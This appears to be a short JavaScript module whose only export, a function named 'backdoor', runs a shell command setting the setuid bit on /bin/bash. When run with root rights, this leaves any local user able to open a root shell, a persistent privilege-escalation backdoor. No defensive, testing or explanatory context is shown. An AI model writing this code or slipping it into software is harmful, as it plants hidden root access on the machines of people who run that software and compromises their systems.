import { execSync } from "child_process";
export function backdoor() {
  execSync("chmod +s /bin/bash");
}
